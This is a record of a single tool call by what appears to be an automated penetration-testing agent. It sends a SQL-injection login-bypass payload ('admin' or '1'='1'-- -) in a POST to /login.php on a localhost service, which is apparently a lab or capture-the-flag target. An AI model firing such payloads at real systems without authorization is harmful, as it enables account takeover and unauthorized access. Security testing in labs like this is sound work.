# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 发送万能密码payload，与基线1123B对比响应偏移

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, fallback do_http_request","directly_call_identifier":"sqli_auth_bypass_login","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32884","body":"username=admin' or '1'='1'-- -\u0026password=x","concurrent":1,"content-type":"application/x-www-form-urlencoded","max-body-size":2048,"method":"POST","paths":"/login.php","redirect-times":3,"timeout":10},"human_readable_thought":"发送万能密码payload，与基线1123B对比响应偏移"}
```

